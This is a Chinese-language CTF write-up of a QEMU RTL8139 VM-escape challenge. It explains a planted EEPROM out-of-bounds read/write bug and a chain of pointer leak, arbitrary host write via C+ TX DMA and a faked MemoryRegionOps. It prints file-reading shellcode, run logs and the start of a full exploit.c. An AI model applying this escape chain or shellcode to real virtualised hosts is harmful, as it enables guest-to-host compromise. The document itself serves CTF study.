---
title: "长城杯网数智安全大赛2026 - QEMU RTL8139 Escape"
description: "RTL8139 EEPROM 越界读写泄漏堆与PIE基址，C+ TX任意写伪造MemoryRegionOps，mprotect+shellcode读flag。"
date: 2026-12-27
author: "AlbusPhos"
category: "Pwn"
subcategory: "QEMU VM Escape"
tags: ["qemu", "vm-escape", "rtl8139", "eeprom", "oob-read-write", "arbitrary-host-write", "memory-region-ops", "mprotect", "shellcode", "pwn"]
difficulty: "Hard"
my_difficulty: "Insane"
event: "长城杯网数智安全大赛2026"
first_blood: false
cve: []
vuln_type: ["out-of-bounds-read-write"]
technique: ["oob-leak", "arbitrary-host-write", "fake-memory-region-ops", "mprotect-shellcode", "multi-fd-exfil"]
---

## Meta Info

### Challenge Statement

> 题目提供一个修改过的 `qemu-system-x86_64`（QEMU 11.1.1）与 Alpine Linux guest 镜像，通过 `run.sh` 以 `-serial stdio -display none -monitor none -no-reboot` 启动一台仅显式添加 `rtl8139` 设备（`mac=52:54:00:12:34:56`）、无 `netdev` 后端的虚拟机。Guest 为 Alpine Linux 3.21.3，内核 `6.12.13-0-virt`，串口控制台以 `root` 空密码登录。目标是从 guest 逃逸到宿主 QEMU 进程，读取宿主容器内的 `/flag`。

### Attachments

| Filename | Size | Type | SHA256 | Notes |
| ------------- | ---------- | --------------- | ------------------ | -------------------- |
| `qemu-system-x86_64` | 29574832 B | ELF 64-bit LSB pie executable, x86-64, stripped | `59dbb3d45913b66d2a4803758b68dfe7ca36f89541c0a5d977c6a6b612a06186` | QEMU 11.1.1；PIE、Full RELRO、NX、Canary、IBT/SHSTK |
| `alpine-virt.iso` | 66060288 B | ISO 9660 CD-ROM filesystem data (DOS/MBR boot sector, bootable) | `f28171c35bbf623aa3cbaec4b8b29297f13095b892c1a283b15970f7eb490f2d` | Alpine Linux 3.21.3 x86_64；内核 `6.12.13-0-virt`，`root` 空密码 |
| `run.sh` | 576 B | Bourne-Again shell script | `8e778de3c0112ab6072351b360ae85e33fb2f45c81b5ebc944cd93c5eccfbe4c` | 启动脚本；默认 `pc-i440fx-11.1`、`-device rtl8139` |
| `libc.so.6` | 2129424 B | ELF 64-bit shared object, stripped | `755a371e86cc9f564ab54f66140747700fb0a103f698f659f2060f707897e09a` | Ubuntu GLIBC `2.39-0ubuntu8.12` |
| `ld-linux-x86-64.so.2` | 236616 B | ELF 64-bit shared object, stripped | `5fc0940888e9d2e1a00e66d6b1a559c36364ee867683652e1074fa576952cc3f` | 配套动态链接器 |
| `pc-bios/` | 14930187 B | QEMU firmware / option ROM directory | —（目录） | 共 91 个文件（含 `keymaps/` 子目录）；`-L ./pc-bios` 加载，随原始附件包分发 |

`exploit.c`、`shellcode.asm`、`shellcode.h` 为本题解题阶段产出的利用代码，不属于题目原始附件。

### Remote / Target

- 远程入口：`ncat --ssl pwn-3b64026bf3.ccb.xctf.org.cn 9999`
- Guest 串口控制台：`login:` 输入 `root`（空密码）
- 目标：逃逸到宿主 QEMU 进程后读取宿主 `/flag`

### Environment

| Tool/Component | Version |
| -------------------- | --------------------------- |
| OS | Kali GNU/Linux Rolling x86_64 |
| musl-gcc | 16.2.0 |
| Ncat (Nmap) | 7.993 |

### Flag

```
flag{l2Zfg3R1tnVeWuPRxnGFOBdNZeFqXtPs}
```

---

## Summary

题目使用 QEMU 11.1.1 的 `rtl8139` 网卡设备，出题人在 `rtl8139_io_writeb` 内联的 EEPROM 93C46 状态机中去掉了地址自增时的 `& 0x3f` 掩码，使 64 项 `contents[]` 数组可按 `uint8_t` 地址越界读写 `RTL8139State` 的 `0x2b78..0x2d77` 区域。

先通过 EEPROM OOB 读泄漏 `cplus_txbuffer` 堆地址与 `bar_io.ops` 算出 PIE 基址，再通过 EEPROM OOB 写篡改 `cplus_txbuffer/len/offset`，利用不带 `TX_LS` 的 C+ TX 描述符把 guest 数据 DMA 写到任意宿主地址；随后写入 shellcode 与伪造的 `MemoryRegionOps`，覆盖 `bar_io.ops/opaque`，用一次 `outb` 触发 `mprotect@plt` 把 shellcode 页改为 RWX，再用 `inb` 跳转执行 shellcode，读取宿主 `/flag` 并向多个宿主 fd 回传。

<details>
<summary>Attack Chain Diagram</summary>

```mermaid
graph TD
    A["RTL8139 EEPROM 状态机 address++ 缺少 & 0x3f"] --> B["EEPROM OOB Read idx 63..255"]
    B --> C["泄漏 cplus_txbuffer 堆地址 + bar_io.ops -> PIE base"]
    C --> D["EEPROM OOB Write 覆盖 cplus_txbuffer / len / offset"]
    D --> E["C+ TX 描述符(OWN|FS|EOR, 无 LS) -> pci_dma_read -> 任意宿主写"]
    E --> F["写入 shellcode + 伪造 MemoryRegionOps"]
    F --> G["覆盖 bar_io.ops / bar_io.opaque"]
    G --> H["outb(BAR0+0xf0, 7) -> mprotect(sc_page, 0xf0, RWX)"]
    H --> I["inb(BAR0+0) -> fake read -> shellcode"]
    I --> J["openat('/flag') + 多 fd write 回传 flag"]
```

</details>

---

## Initial Recon

### Observed Information

```bash
$ file qemu-system-x86_64
qemu-system-x86_64: ELF 64-bit LSB pie executable, x86-64, version 1 (SYSV), dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2, BuildID[sha1]=1aef6aa02735c88e1338156a42cd71d88017fd53, for GNU/Linux 3.2.0, stripped
```

```bash
$ cat run.sh
#!/bin/bash
# Local reproduction of the challenge VM.
#
#   ./run.sh
#
# Boots the bundled Alpine Linux guest with the patched qemu-system-x86_64.
# The guest serial console is attached to stdio (login: root, empty password).
# The bundled pc-bios/ directory contains the BIOS / option ROM files, so no
# system-wide qemu installation is required.
set -e
cd "$(dirname "$0")"

exec ./qemu-system-x86_64 \
    -L ./pc-bios \
    -m 1024 \
    -cdrom alpine-virt.iso \
    -boot d -display none -serial stdio -monitor none -no-reboot \
    -device rtl8139,mac=52:54:00:12:34:56
```

- 默认机器类型是 `pc-i440fx-11.1`（不是 q35）：没有 PCIe root port，没有 MMCONFIG；ACPI PCI hotplug 位于 I/O 空间 `0xae00-0xae17`，PCI DMA 只访问内存地址空间，无法命中。
- 仅显式添加了一个虚拟设备：`rtl8139`，PCI 地址 `00:04.0`，且没有 `-netdev`，设备没有网络后端。
- `-monitor none`，没有 HMP/QMP 交互通道。
- Alpine guest 内核没有编译 Realtek 网卡驱动，需要 root 直接通过 PCI I/O / MMIO 操作设备。
- QEMU 为 `11.1.1`，PIE、stripped，并启用 Full RELRO、NX、Canary、IBT/SHSTK 标记；编译信息为 `GCC (Ubuntu 13.3.0-6ubuntu2~24.04.2) 13.3.0`，构建目录为 `ciscn-pwn`。
- 附件 `libc.so.6` 为 Ubuntu GLIBC `2.39-0ubuntu8.12`。
- Guest 为 Alpine Linux 3.21.3，内核 `6.12.13-0-virt`，串口控制台以 `root` 空密码登录。

### Decision Reasoning

基于以上信息的方向判断：

- 看到 QEMU 11.1.1 + RTL8139，第一反应是公开的 **CVE-2026-128868**（RTL8139 C+ loopback DMA 重入，写自身 PCIe root port Slot Control 触发 hotplug UAF）。该修复在 11.1.4 才合入，附件 11.1.1 确实未修复；但本题是 `pc-i440fx-11.1` 拓扑，没有 PCIe root port / MMCONFIG，公开触发路径不可用 → 排除该 CVE，转向寻找出题人自定义修改。
- 上游 QEMU v11.1.1 可用同版本 GCC 重编译做二进制 diff；若只有个别函数大小异常，就能直接定位自定义漏洞点。
- Guest 没有网卡驱动、没有 monitor、没有网络后端 → 必须从 guest root 通过 PCI I/O 直接驱动 `rtl8139`，并使用设备自身的 C+ 模式交互。
- PIE + Full RELRO + NX + Canary + IBT 且 guest 无法直接读宿主内存 → 预期先用设备漏洞泄漏宿主指针和 PIE 基址，再寻找设备 DMA 原语构造任意写；最终不必绕过 ELF 保护，只要把宿主页改为可执行并跳到自己写入的 shellcode 即可。

---

## Workflow

### Step 1: 排除 CVE-2026-128868 并定位二进制差异

CVE-2026-128868 的公开利用依赖 RTL8139 C+ loopback DMA 写回自身 PCIe root port 的 Slot Control，再触发 PCIe hotplug UAF。附件 11.1.1 中 DMA 使用的仍是 `MEMTXATTRS_UNSPECIFIED`（`0x100000000`），而不是修复后的 `MemTxAttrs{.memory = true}`，说明确实没有打这个修复。但本题的 `pc-i440fx-11.1` 拓扑没有 PCIe root port 与 MMCONFIG，ACPI PCI hotplug 寄存器位于 I/O 端口 `0xae00-0xae17`，不在 PCI DMA 可访问的内存地址空间内，因此公开触发路径不可用。真正漏洞是出题人在 `hw/net/rtl8139.c` 中改出来的 **EEPROM 93C46 状态机越界读写**。

用 Ubuntu 24.04 + GCC 13.3 从官方 QEMU v11.1.1 源码重新编译，并对比 RTL8139 各函数大小：

| 函数 | 挑战二进制 | 上游 v11.1.1 |
|---|---:|---:|
| `rtl8139_receive` | `0x6f1` | `0x6f1` |
| `rtl8139_ioport_write` | `0x8c1` | `0x8c1` |
| `rtl8139_transfer_frame` | `0x17c` | `0x17c` |
| `rtl8139_transmit_one` | `0x15f` | `0x15f` |
| **`rtl8139_io_writeb`** | **`0xdf4`** | **`0xdd1`** |

只有 `rtl8139_io_writeb` 大了 `0x23` 字节，且 C+ TX 与 EEPROM 状态机都被内联在这个函数里。对应关键地址：

```text
rtl8139_io_writeb = PIE + 0x576870
rtl8139_io_ops    = PIE + 0x1a7b640
mprotect@plt      = PIE + 0x34a280
```

#### 被修改的 EEPROM 状态机

上游 `prom9346_decode_command()` 中写命令 `01AAAAAA` 会把模式设为 `Chip9346_none`：

```c
case Chip9346_op_write:
    eeprom->address = command & EEPROM_9346_ADDR_MASK;
    eeprom->input = 0;
    eeprom->tick = 0;
    eeprom->mode = Chip9346_none; /* Chip9346_data_write */
```

上游 `Chip9346_data_read` 在读完 16 bit 后直接回到 `enter_command_mode`：

```c
case Chip9346_data_read:
    eeprom->eedo = (eeprom->output & 0x8000) ? 1 : 0;
    eeprom->output <<= 1;
    if (eeprom->tick == 16) {
        eeprom->mode = Chip9346_enter_command_mode;
        eeprom->input = 0;
        eeprom->tick = 0;
    }
```

挑战二进制中实际行为变成了：

1. 写命令 `0x40 | addr` 把 `mode` 设为 `Chip9346_data_write`（4），而不是 `none`；
2. `data_read` 每输出 16 bit 后：
   - `address++`
   - **没有 `& EEPROM_9346_ADDR_MASK`（`0x3f`）**
   - 直接读取 `contents[address]`
   - 保持 `data_read` 模式；
3. `data_write` 每接收 16 bit 后：
   - `contents[address] = input`
   - `address++`
   - **同样没有 `& 0x3f`**
   - 保持 `data_write` 模式。

反汇编（写状态）：

```asm
movzx  esi, BYTE PTR [rbx+0x2c00]        ; esi = eeprom.address
mov    rdx, rsi
mov    WORD PTR [rbx+rsi*2+0x2b78], ax   ; contents[address] = input
xor    esi, esi
add    edx, 1
mov    DWORD PTR [rbx+0x2bfc], esi       ; tick = 0
mov    BYTE PTR [rbx+0x2c00], dl         ; address++，没有 & 0x3f
mov    WORD PTR [rbx+0x2c02], 0          ; input = 0
```

反汇编（读状态）：

```asm
movzx  eax, BYTE PTR [rbx+0x2c00]        ; address
xor    edi, edi
add    eax, 1
mov    BYTE PTR [rbx+0x2c00], al         ; address++，没有 & 0x3f
movzx  eax, al
movzx  eax, WORD PTR [rbx+rax*2+0x2b78]  ; contents[address]，越界读
mov    DWORD PTR [rbx+0x2bfc], edi       ; tick = 0
mov    WORD PTR [rbx+0x2c04], ax         ; output = contents[address]
```

> 漏洞根因：EEPROM 93C46 状态机在 16 bit 读/写完成后自增 `uint8_t address` 时缺少 `& EEPROM_9346_ADDR_MASK`，且连续读/写结束后不再回到命令模式，于是 `contents[address]` 变成可连续访问 `idx 0..255` 的越界读写原语。

---

### Step 2: EEPROM 越界读写范围与状态字段保持

`EEprom9346.contents` 只有 64 个 16-bit 元素（`0x2b78..0x2bf7`），但 `address` 是 `uint8_t`，可达 `0..255`。第 `idx` 个 EEPROM word 对应宿主内存：

```text
RTL8139State + 0x2b78 + 2 * idx
```

因此可顺序读写的范围为：

```text
idx 0..255  ->  RTL8139State + 0x2b78 .. 0x2d77
```

#### `RTL8139State` 关键偏移

| EEPROM idx | 状态偏移 | 字段 |
|---:|---:|---|
| 0..63 | `0x2b78..0x2bf7` | `eeprom.contents[64]` |
| 64..65 | `0x2bf8` | `eeprom.mode` |
| 66..67 | `0x2bfc` | `eeprom.tick` |
| 68 | `0x2c00` | `eeprom.address` |
| 69 | `0x2c02` | `eeprom.input` |
| 70 | `0x2c04` | `eeprom.output` |
| 71 | `0x2c06` | `eecs / eesk` |
| 72 | `0x2c08` | `eedi / eedo` |
| 74..75 | `0x2c0c` | `TCTR` |
| 76..77 | `0x2c10` | `TimerInt` |
| 80..83 | `0x2c18` | `TCTR_base` |
| 84..115 | `0x2c20..0x2c5f` | `tally_counters` |
| **116..119** | **`0x2c60`** | **`cplus_txbuffer`** |
| **120..121** | **`0x2c68`** | **`cplus_txbuffer_len`** |
| **122..123** | **`0x2c6c`** | **`cplus_txbuffer_offset`** |
| 124..127 | `0x2c70` | `timer` |
| 132.. | `0x2c80` | `bar_io`（`MemoryRegion`） |
| 164..167 | `0x2cc0` | `bar_io.owner` |
| 168..171 | `0x2cc8` | `bar_io.dev` |
| **172..175** | **`0x2cd0`** | **`bar_io.ops`** |
| **176..179** | **`0x2cd8`** | **`bar_io.opaque`** |
| 248..251 | `0x2d68` | `bar_io.name` |

#### EEPROM bit-bang 协议

通过 `Cfg9346`（寄存器偏移 `0x50`）操作 EEPROM：

```c
#define EECLK (1 << 2)
#define EEDO  (1 << 0)

/* val = 0x80 | (eecs<<3) | (eesk<<2) | (eedi<<1) */
outb(pbase + 0x50, val);
int eedo = inb(pbase + 0x50) & 1;
```

时序：

1. `EECS=0 -> 1`：进入 `enter_command_mode`；
2. 发送起始位 `1`（`EESK` 上升沿且 `EEDI=1`）进入 `read_command`；
3. 发送 8 位命令（MSB first）：
   - 读命令：`0x80 | start_addr`
   - 写命令：`0x40 | start_addr`
4. 之后每 16 个 `EESK` 上升沿读取/写入一个 16-bit word（MSB first）；
5. 由于地址自增不回绕，可以连续访问 idx 63..255。

#### 越界写时必须保持的状态字段

从 idx 63 开始连续写时，会覆盖 EEPROM 自己的状态字段。为保证状态机继续工作，需要填入：

| idx | 写入值 | 作用 |
|---:|---:|---|
| 64 | `0x0004` | 保持 `mode = Chip9346_data_write` |
| 65 | `0x0000` | `mode` 高 16 位 |
| 66..67 | `0x0000` | `tick`，写后代码还会清零 |
| 68..70 | 任意/0 | `address` / `input` / `output`，写后部分会被代码覆盖 |
| 71 | `0x0001` | `eecs=1, eesk=0`，保证后续 `EESK` 上升沿仍有效 |
| 72 | `0x0000` | `eedi/eedo`，下次边沿会覆盖 |

其余中间字段（`TCTR`、`TimerInt`、`TCTR_base`、tally counters）填 0 即可，不影响 EEPROM 状态机。

---

### Step 3: Guest 环境准备与泄漏 `cplus_txbuffer` / PIE 基址

#### Guest 侧设备准备

1. `iopl(3)` 获取端口 I/O 权限；
2. 扫描 PCI 配置空间（CF8/CFC）寻找 `vendor/device = 0x10ec:0x8139`，得到 `dev = 4`；
3. 写 PCI Command，置位 I/O + Memory + Bus Master（`0x0007`）；
4. 读 BAR0 得到 I/O 基址（本题为 `0xc000`，BAR0 原值 `0xc001`）；
5. 分配一页匿名内存，`mlock`，读 `/proc/self/pagemap` 获取 guest 物理地址，作为：
   - TX 描述符环（页偏移 0）
   - TX 数据缓冲区（页偏移 `0x100`）

初始化设备并分配 `cplus_txbuffer`：

```c
outb(pbase + 0x37, 0x10); /* CmdReset */
outb(pbase + 0x37, 0x0c); /* RxEnb | TxEnb，重置 currCPlusTxDesc */
outw(pbase + 0xe0, 0x0003); /* CPlusRxEnb | CPlusTxEnb */
outl(pbase + 0x40, 0x00000000); /* 关闭 TxLoopBack */
outl(pbase + 0x20, phys_lo); /* TxAddr0 */
outl(pbase + 0x24, phys_hi); /* TxAddr1 */
```

构造 C+ TX descriptor：

```c
dw0 = TX_OWN | TX_FS | TX_EOR | 32; /* 不带 TX_LS */
dw1 = 0;
buf_lo/hi = guest_phys(data);
```

向 `TxPoll` 写入 `0x40`：

```c
outb(pbase + 0xd9, 0x40);
```

由于没有设置 `TX_LS`，`rtl8139_cplus_transmit_one()` 会执行：

- 发现 `s->cplus_txbuffer == NULL`，调用 `g_malloc(0x10000)` 分配 64 KiB；
- 从 guest 读取 32 字节；
- 因为不是最后一个 segment，不发送、不释放，`s->cplus_txbuffer` 保持非空。

#### EEPROM 越界读泄漏

从 idx 63 开始发送 READ 命令 `0x80 | 63`，连续读 193 个 word（覆盖 idx 63..255）：

```c
eep_start_cmd(0x80 | 63);
for (int i = 0; i < 193; i++)
    words[i] = eep_read_word();
eep_cfg(0x80); /* CS=0 */
```

读取并重组：

- `idx 116..119` -> `cplus_txbuffer`（堆地址）
- `idx 124..127` -> `timer`
- `idx 164..167` -> `bar_io.owner`（`RTL8139State *s`）
- `idx 172..175` -> `bar_io.ops`（`PIE + 0x1a7b640`）
- `idx 176..179` -> `bar_io.opaque`（也等于 `s`）

计算：

```c
pie_base = bar_io_ops - 0x1a7b640;
mprotect_plt = pie_base + 0x34a280;
```

本地实测输出示例：

```text
[+] leaks: txbuf=0x7efe085f8160 timer=0x557c10c03070 owner=0x557c10bff5e0
[+] leaks: bar_io.ops=0x557c062f8640 bar_io.opaque=0x557c10bff5e0
[+] pie=0x557c0487d000 mprotect@plt=0x557c04bc7280
```

> 一次 EEPROM OOB 读同时拿到了非 PIE 区域的堆指针与 PIE 段内的 `bar_io.ops`，足以计算 `cplus_txbuffer` 所在页、伪造 `MemoryRegionOps` 地址和 `mprotect@plt`，不需要泄漏 libc 基址。

---

### Step 4: C+ TX 任意宿主写

通过 EEPROM OOB 写，从 idx 63 连续写到 idx 123，修改：

- `cplus_txbuffer`（idx 116..119）= 目标宿主地址
- `cplus_txbuffer_len`（idx 120..121）= `0x7fffffff`
- `cplus_txbuffer_offset`（idx 122..123）= `0`

然后构造新的 C+ TX descriptor：

```c
dw0 = TX_OWN | TX_FS | TX_EOR | len; /* 仍然不设置 TX_LS */
buf_lo/hi = guest_phys(src_data);
```

触发 `TxPoll` 后，`rtl8139_cplus_transmit_one()` 中：

```c
if (!s->cplus_txbuffer) { ... } /* 已有非 NULL 指针，跳过分配 */

if (txdw0 & CP_TX_FS)
    s->cplus_txbuffer_offset = 0;

pci_dma_read(d, tx_addr,
             s->cplus_txbuffer + s->cplus_txbuffer_offset, txsize);
```

由于 `cplus_txbuffer` 已被改为目标宿主地址，`pci_dma_read` 会把 guest 物理内存中的数据直接写入该宿主地址，得到**任意宿主地址写**。

代码中先做一次自测：写入 `s+0x2c20`（tally counter `TxOk`），再用 EEPROM 读回验证：

```text
[*] arb-write self-test: wrote 0x1122334455667788 read 0x1122334455667788 OK
```

---

### Step 5: 伪造 `MemoryRegionOps` 劫持控制流

在泄漏的 `cplus_txbuffer` 64 KiB 空间内放置：

- `sc_page = (txbuf + 0xfff) & ~0xfff`：shellcode 所在页；
- `fake_ops = (txbuf + 0x8000) & ~0xf`：伪造的 `MemoryRegionOps`。

`MemoryRegionOps` 布局（`0x50` 字节）：

| 偏移 | 字段 | 值 |
|---:|---|---|
| `+0x00` | `.read` | `sc_page` |
| `+0x08` | `.write` | `mprotect@plt` |
| `+0x10` | `.read_with_attrs` | 0 |
| `+0x18` | `.write_with_attrs` | 0 |
| `+0x20` | `.endianness` | 2（`DEVICE_LITTLE_ENDIAN`） |
| `+0x28` | `.valid.min_access_size` | 0（不额外限制） |
| `+0x2c` | `.valid.max_access_size` | 0（不额外限制） |
| `+0x30` | `.valid.unaligned` | 0 |
| `+0x38` | `.valid.accepts` | 0 |
| `+0x40` | `.impl.min_access_size` | 1 |
| `+0x44` | `.impl.max_access_size` | 4 |

使用任意宿主写，将 `s + 0x2cd0` 开始的 16 字节覆盖为：

```c
*(uint64_t *)(s + 0x2cd0) = fake_ops;   /* bar_io.ops */
*(uint64_t *)(s + 0x2cd8) = sc_page;    /* bar_io.opaque */
```

此时 `bar_io` 的 `MemoryRegionOps` 已指向攻击者控制的数据。

#### 触发 `mprotect` + shellcode

Guest 执行：

```c
outb(pbase + 0xf0, 7);
```

触发路径：

```text
guest outb
 -> rtl8139 BAR0 MemoryRegion
 -> memory_region_dispatch_write
 -> memory_region_access_valid (fake valid 全 0 -> 通过)
 -> memory_region_write_accessor
 -> fake_ops->write(opaque=sc_page, addr=0xf0, data=7, size=1)
 -> mprotect(sc_page, 0xf0, PROT_READ|PROT_WRITE|PROT_EXEC)
```

Linux 的 `mprotect` 会把长度向上取整到页大小，因此 `len=0xf0` 足以将整个 shellcode 页设为 RWX。

随后执行：

```c
inb(pbase + 0x00);
```

触发：

```text
fake_ops->read(opaque=sc_page, addr=0, size=1)
 -> 跳转到 sc_page 执行 shellcode
```

---

### Step 6: Shellcode 多 fd 回传

Shellcode 位于泄漏的 `cplus_txbuffer` 内的页对齐地址 `sc_page`，以 `endbr64` 开头（兼容 IBT），全部使用原始系统调用：

1. `openat(AT_FDCWD, "/flag", O_RDONLY)`；
2. `read(fd, stack_buf, 0x200)`；
3. 对 fd `0..95`：
   - `fcntl(fd, F_SETFL, O_NONBLOCK)` 防止阻塞；
   - `write(fd, buf, len)`；
4. `exit_group(0)`。

遍历 host 进程多个 fd 的目的是兼容不同远程部署方式：

- 若 QEMU 使用 `-serial stdio`，flag 会写到 fd 0/1/2 对应的串口/TCP；
- 若 QEMU 使用 `-serial tcp` 或 pty，串口 socket/pty 也会在低 fd 中，循环写可命中。

本地测试时额外加入了 fallback 路径（原文为本地临时目录路径，此处等长脱敏为 `/tmp/host_flag_test_01234567`），最终远程版本优先读取 `/flag`。

Shellcode 汇编（NASM）：

```asm
BITS 64
org 0
_start:
    endbr64
    ; openat(AT_FDCWD, "/flag", O_RDONLY, 0)
    mov eax, 257
    mov rdi, -100
    lea rsi, [rel path_flag]
    xor edx, edx
    xor r10d, r10d
    syscall
    test eax, eax
    jns got_fd

    ; fallback for local test
    mov eax, 257
    mov rdi, -100
    lea rsi, [rel path_test]
    xor edx, edx
    xor r10d, r10d
    syscall
    test eax, eax
    jns got_fd

    mov r13d, 7
    lea r14, [rel noflag]
    jmp write_loop_start

got_fd:
    mov r12d, eax
    sub rsp, 0x200
    mov eax, 0
    mov edi, r12d
    mov rsi, rsp
    mov edx, 0x200
    syscall
    test eax, eax
    jle fail_zero
    mov r13d, eax
    mov r14, rsp

write_loop_start:
    xor ebx, ebx
fd_loop:
    mov eax, 72        ; fcntl
    mov edi, ebx
    mov esi, 4         ; F_SETFL
    mov edx, 0x800     ; O_NONBLOCK
    syscall

    mov eax, 1         ; write
    mov edi, ebx
    mov rsi, r14
    mov edx, r13d
    syscall

    inc ebx
    cmp ebx, 96
    jb fd_loop

    mov eax, 231       ; exit_group
    xor edi, edi
    syscall

fail_zero:
    mov r13d, 7
    lea r14, [rel noflag]
    jmp write_loop_start

path_flag: db "/flag",0
path_test: db "/tmp/host_flag_test_01234567",0
noflag:    db "NOFLAG",10
```

长度 226 字节；生成后以 `static const unsigned char shellcode[]`（226 字节）与 `static const unsigned int shellcode_len = 226;` 的形式放入 `shellcode.h`。

---

### Step 7: 本地验证

编译静态 musl exploit：

```bash
musl-gcc -static -Os -s -o exp exploit.c
gzip -9 -c exp > exp.gz
```

在宿主创建测试文件：

```bash
echo 'LOCAL_FLAG{test_flag_1234567890}' > /tmp/host_flag_test_01234567
```

本地启动 `run.sh`，自动登录 Alpine guest，上传并执行 exploit，输出：

```text
[*] rtl8139 escape exploit starting
[+] rtl8139 at 00:04.0
[+] BAR0=0x0000c001 -> io base 0xc000, cmd=0x107
[+] dma_page=0x7f107b33f000 phys=0xffa0000
[+] device reset/configured, tx ring phys=0xffa0000
[+] initial C+ Tx issued (cplus_txbuffer allocated)
[+] leaks: txbuf=0x7efe085f8160 timer=0x557c10c03070 owner=0x557c10bff5e0
[+] leaks: bar_io.ops=0x557c062f8640 bar_io.opaque=0x557c10bff5e0
[+] pie=0x557c0487d000 mprotect@plt=0x557c04bc7280 sc_addr=0x7efe085f9000 fake_ops=0x7efe08600160
[*] arb-write self-test: wrote 0x1122334455667788 read 0x1122334455667788 OK
[+] shellcode written to host 0x7efe085f9000 (226 bytes)
[+] fake MemoryRegionOps written to host 0x7efe08600160
[+] bar_io.ops/opaque overwritten, triggering mprotect + shellcode
LOCAL_FLAG{test_flag_1234567890}
LOCAL_FLAG{test_flag_1234567890}
```

QEMU 进程随后退出，说明控制流劫持与宿主文件读取均成功。

---

### Step 8: 远程利用

远程入口：

```bash
ncat --ssl pwn-3b64026bf3.ccb.xctf.org.cn 9999
```

交互流程：

1. 等待 Alpine `login:`，输入 `root`（空密码）；
2. 关闭回显，避免上传时串口回显占满带宽：

   ```sh
   stty -echo -onlcr 2>/dev/null; export TERM=dumb
   ```

3. 将 `exp.gz` 进行 base64，分块发送到 guest：

   ```sh
   printf '%s' '<chunk>' >> /tmp/exp.b64
   ```

   建议每块 1024–2048 个字符，并采用逐块 lock-step（等 guest 输出 marker 后再发下一块）；终端规范行缓冲为 4096 字节，3072 以上块大小有被截断风险。
4. 还原并赋权：

   ```sh
   base64 -d /tmp/exp.b64 > /tmp/exp.gz
   gzip -dc /tmp/exp.gz > /tmp/exp
   chmod +x /tmp/exp
   ```

5. 运行 `/tmp/exp`。

#### 远程结果

```text
[*] rtl8139 escape exploit starting
[+] rtl8139 at 00:04.0
[+] BAR0=0x0000c001 -> io base 0xc000, cmd=0x107
[+] dma_page=0x7f8140b8c000 phys=0x245e000
[+] device reset/configured, tx ring phys=0x245e000
[+] initial C+ Tx issued (cplus_txbuffer allocated)
[+] leaks: txbuf=0x7f8080d1fb90 timer=0x5580d64708e0 owner=0x5580d646c090
[+] leaks: bar_io.ops=0x5580a4593640 bar_io.opaque=0x5580d646c090
[+] pie=0x5580a2b18000 mprotect@plt=0x5580a2e62280 sc_addr=0x7f8080d20000 fake_ops=0x7f8080d27b90
[*] arb-write self-test: wrote 0x1122334455667788 read 0x1122334455667788 OK
[+] shellcode written to host 0x7f8080d20000 (226 bytes)
[+] fake MemoryRegionOps written to host 0x7f8080d27b90
[+] bar_io.ops/opaque overwritten, triggering mprotect + shellcode
flag{l2Zfg3R1tnVeWuPRxnGFOBdNZeFqXtPs}
flag{l2Zfg3R1tnVeWuPRxnGFOBdNZeFqXtPs}
flag{l2Zfg3R1tnVeWuPRxnGFOBdNZeFqXtPs}
```

---

### Complete Exploit

`exploit.c` 完整利用代码：

```c
#define _GNU_SOURCE
#include <stdio.h>
#include <stdint.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <fcntl.h>
#include <errno.h>
#include <sys/mman.h>
#include <sys/syscall.h>
#include <sys/types.h>
#include <sys/stat.h>
#include "shellcode.h"

#define PORT_CF8 0xcf8
#define PORT_CFC 0xcfc

/* rtl8139 register offsets */
#define R_TXADDR0   0x20
#define R_CHIPCMD   0x37
#define R_TXCONFIG  0x40
#define R_CFG9346   0x50
#define R_TXPOLL    0xd9
#define R_CPCMD     0xe0

/* C+ Tx descriptor bits */
#define TX_OWN 0x80000000u
#define TX_EOR 0x40000000u
#define TX_FS  0x20000000u
#define TX_LS  0x10000000u

/* Known PIE offsets in challenge qemu-system-x86_64 */
#define OFF_RTL8139_IO_OPS 0x1a7b640ULL
#define OFF_MPROTECT_PLT   0x34a280ULL

struct tx_desc {
    uint32_t dw0, dw1, buf_lo, buf_hi;
};

static uint16_t pbase;
static uint8_t *dma_page;
static uint64_t dma_phys;
static uint8_t *guest_data; /* dma_page + 0x100, same physical page */

static inline void outb_p(uint16_t port, uint8_t v)
{
    __asm__ volatile("outb %0, %1" : : "a"(v), "Nd"(port));
}
static inline void outw_p(uint16_t port, uint16_t v)
{
    __asm__ volatile("outw %0, %1" : : "a"(v), "Nd"(port));
}
static inline void outl_p(uint16_t port, uint32_t v)
{
    __asm__ volatile("outl %0, %1" : : "a"(v), "Nd"(port));
}
static inline uint8_t inb_p(uint16_t port)
{
    uint8_t v;
    __asm__ volatile("inb %1, %0" : "=a"(v) : "Nd"(port));
    return v;
}
static inline uint16_t inw_p(uint16_t port)
{
    uint16_t v;
    __asm__ volatile("inw %1, %0" : "=a"(v) : "Nd"(port));
    return v;
}
static inline uint32_t inl_p(uint16_t port)
{
    uint32_t v;
    __asm__ volatile("inl %1, %0" : "=a"(v) : "Nd"(port));
    return v;
}

static void die(const char *msg)
{
    fprintf(stderr, "[-] %s (errno=%d %s)\n", msg, errno, strerror(errno));
    exit(1);
}

static uint64_t virt_to_phys(void *addr)
{
    uint64_t va = (uint64_t)(uintptr_t)addr;
    uint64_t off = (va >> 12) * 8;
    int fd = open("/proc/self/pagemap", O_RDONLY);
    if (fd < 0) die("open pagemap");
    uint64_t ent = 0;
    if (pread(fd, &ent, 8, off) != 8) die("pread pagemap");
    close(fd);
    if (!(ent & (1ULL << 63))) {
        fprintf(stderr, "[-] pagemap not present: %llx\n", (unsigned long long)ent);
        exit(1);
    }
    uint64_t pfn = ent & ((1ULL << 55) - 1);
    if (!pfn) {
        fprintf(stderr, "[-] pagemap pfn zero: %llx\n", (unsigned long long)ent);
        exit(1);
    }
    return (pfn << 12) | (va & 0xfff);
}

static uint32_t pci_cfg_read32(int dev, int off)
{
    outl_p(PORT_CF8, 0x80000000u | ((uint32_t)dev << 11) | (off & 0xfc));
    return inl_p(PORT_CFC);
}
static uint16_t pci_cfg_read16(int dev, int off)
{
    outl_p(PORT_CF8, 0x80000000u | ((uint32_t)dev << 11) | (off & 0xfc));
    return inw_p(PORT_CFC + (off & 2));
}
static void pci_cfg_write16(int dev, int off, uint16_t v)
{
    outl_p(PORT_CF8, 0x80000000u | ((uint32_t)dev << 11) | (off & 0xfc));
    outw_p(PORT_CFC + (off & 2), v);
}
static void pci_cfg_write32(int dev, int off, uint32_t v)
{
